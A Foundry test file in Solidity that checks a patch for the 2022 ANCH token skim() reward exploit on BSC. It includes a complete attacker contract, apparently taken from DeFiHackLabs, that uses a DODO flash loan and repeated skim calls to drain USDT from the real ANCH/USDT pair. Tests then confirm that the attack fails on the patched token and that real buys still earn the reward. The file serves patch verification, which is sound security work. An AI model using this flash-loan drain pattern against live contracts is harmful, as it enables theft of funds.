// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the ANCH (BSC, Aug 2022) skim() reward exploit.
//
// The fix (patch/fix.diff): ANCHToken pays its 0.05% buy reward only when the transfer
// out of the pair is a real swap (`_isSwapBuy()`: ANCH leaves the reserve while the quote
// token's input sits above its reserve), and no longer pays a reward on transfers INTO the
// pair. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/ANCHToken.sol) compiled with the on-chain contract's exact compiler settings,
// immutables carried over; it is built by crypto-training's scripts/build-poc-patch.mjs and
// is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-08-ANCH_exp --match-path test/ANCH_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IANCH is IERC20Like {
    function txReward(address) external view returns (uint256);
}

interface IPair {
    function skim(address to) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IDPP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IANCH constant ANCH = IANCH(0xA4f5d4aFd6b9226b3004dD276A9F778EB75f2e9e);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IPair constant PAIR = IPair(0xaD0dA05b9C20fa541012eE2e89AC99A864CC68Bb);
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant DODO = 0xDa26Dd3c1B917Fbf733226e9e71189ABb4919E3f;

/// The DeFiHackLabs attack from test/ANCH_exp.sol (run inline there), moved into its own
/// contract so it can run against both versions. Same calls, same constants.
contract ANCHAttacker {
    function run() external {
        USDT.approve(address(ROUTER), type(uint256).max);
        ANCH.approve(address(ROUTER), type(uint256).max);
        IDPP(DODO).flashLoan(0, 50_000 * 1e18, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        _swap(address(USDT), address(ANCH), USDT.balanceOf(address(this)));
        ANCH.transfer(address(PAIR), ANCH.balanceOf(address(this)));
        for (uint256 index = 0; index < 60; index++) {
            PAIR.skim(address(PAIR));
        }
        PAIR.skim(address(this));
        _swap(address(ANCH), address(USDT), ANCH.balanceOf(address(this)));
        USDT.transfer(DODO, 50_000 * 1e18);
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn) internal {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, address(this), block.timestamp);
    }
}

contract ANCHPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa4f5d4afd6b9226b3004dd276a9f778eb75f2e9e.hex";
    uint256 constant MIN_TXN = 10_000 * 1e18; // ANCHToken.minTxnAmount at the fork block

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 20_302_534);
        vm.label(address(ANCH), "ANCH");
        vm.label(address(USDT), "USDT");
        vm.label(address(PAIR), "ANCH/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(address(ANCH), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _buy(address who, uint256 usdtIn) internal returns (uint256 got) {
        deal(address(USDT), who, usdtIn);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(ANCH);
        uint256 before = ANCH.balanceOf(who);
        vm.startPrank(who);
        USDT.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(usdtIn, 0, path, who, block.timestamp);
        vm.stopPrank();
        got = ANCH.balanceOf(who) - before;
    }

    /// Control: on the original ANCHToken the attack drains USDT out of the pair.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        uint256 poolBefore = ANCH.balanceOf(address(ANCH));
        ANCHAttacker attacker = new ANCHAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT lost", pairUsdtBefore - USDT.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("vulnerable: ANCH reward pool paid out", poolBefore - ANCH.balanceOf(address(ANCH)), 18);
        assertGt(profit, 500 * 1e18, "the vulnerable token is exploitable");
    }

    /// The same attack against the patched token: the 61 skims earn nothing, so the attacker
    /// cannot repay the flash loan and the whole transaction reverts. Nothing leaves the pair.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        uint256 pairAnchBefore = ANCH.balanceOf(address(PAIR));
        uint256 poolBefore = ANCH.balanceOf(address(ANCH));
        ANCHAttacker attacker = new ANCHAttacker();

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        assertEq(USDT.balanceOf(address(attacker)), 0, "no profit");
        assertEq(USDT.balanceOf(address(PAIR)), pairUsdtBefore, "pair keeps its USDT");
        assertEq(ANCH.balanceOf(address(PAIR)), pairAnchBefore, "pair keeps its ANCH");
        assertEq(ANCH.balanceOf(address(ANCH)), poolBefore, "reward pool untouched");
    }

    /// Without the final repayment (so nothing reverts): skim(pair) x60 and skim(attacker)
    /// mint no reward on the patched token, and the round trip loses USDT to the pool fees.
    function test_patched_skimMintsNoReward() public {
        _applyPatch();
        address attacker = makeAddr("attacker");
        uint256 bought = _buy(attacker, 50_000 * 1e18);
        uint256 poolBefore = ANCH.balanceOf(address(ANCH));

        vm.startPrank(attacker);
        ANCH.transfer(address(PAIR), bought);
        uint256 pairBalance = ANCH.balanceOf(address(PAIR));
        for (uint256 i = 0; i < 60; i++) {
            PAIR.skim(address(PAIR));
        }
        assertEq(ANCH.balanceOf(address(PAIR)), pairBalance, "skim(pair) no longer grows the surplus");
        PAIR.skim(attacker);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: ANCH bought", bought, 18);
        emit log_named_decimal_uint("patched: ANCH back after skims", ANCH.balanceOf(attacker), 18);
        assertEq(ANCH.balanceOf(attacker), bought, "skims return exactly what was sent in");
        assertEq(ANCH.balanceOf(address(ANCH)), poolBefore, "no reward paid from the pool");

        // Selling it back returns less than the 50,000 USDT the attack must repay.
        address[] memory path = new address[](2);
        path[0] = address(ANCH);
        path[1] = address(USDT);
        vm.startPrank(attacker);
        ANCH.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(bought, 0, path, attacker, block.timestamp);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: USDT after selling back", USDT.balanceOf(attacker), 18);
        assertLt(USDT.balanceOf(attacker), 50_000 * 1e18, "round trip loses USDT: the flash loan cannot be repaid");
    }

    /// The patch keeps the trade reward for real buys and normal transfers working.
    function test_patched_realBuyStillRewarded() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        (, uint112 anchReserve,) = PAIR.getReserves(); // token0 = USDT, token1 = ANCH
        uint256 poolBefore = ANCH.balanceOf(address(ANCH));

        uint256 got = _buy(alice, 5_000 * 1e18);
        uint256 reward = ANCH.txReward(alice);
        uint256 swapOut = uint256(anchReserve) - ANCH.balanceOf(address(PAIR));
        emit log_named_decimal_uint("patched: alice bought (swap output)", swapOut, 18);
        emit log_named_decimal_uint("patched: alice buy reward", reward, 18);
        assertGe(swapOut, MIN_TXN, "buy is above minTxnAmount");
        assertEq(reward, swapOut * 5 / 10_000, "0.05% buy reward still paid on a real swap");
        assertEq(got, swapOut + reward, "alice receives swap output plus reward");
        assertEq(poolBefore - ANCH.balanceOf(address(ANCH)), reward, "reward comes from the pool");

        vm.prank(alice);
        ANCH.transfer(bob, 1_000 * 1e18);
        assertEq(ANCH.balanceOf(bob), 1_000 * 1e18, "plain transfer works");

        // Selling still works (no reward on the way in).
        address[] memory path = new address[](2);
        path[0] = address(ANCH);
        path[1] = address(USDT);
        uint256 sell = ANCH.balanceOf(alice);
        vm.startPrank(alice);
        ANCH.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(sell, 0, path, alice, block.timestamp);
        vm.stopPrank();
        assertEq(ANCH.balanceOf(alice), 0, "alice sold everything");
        assertEq(ANCH.txReward(alice), reward, "no sell reward");
        assertGt(USDT.balanceOf(alice), 4_000 * 1e18, "alice got USDT back");
    }
}
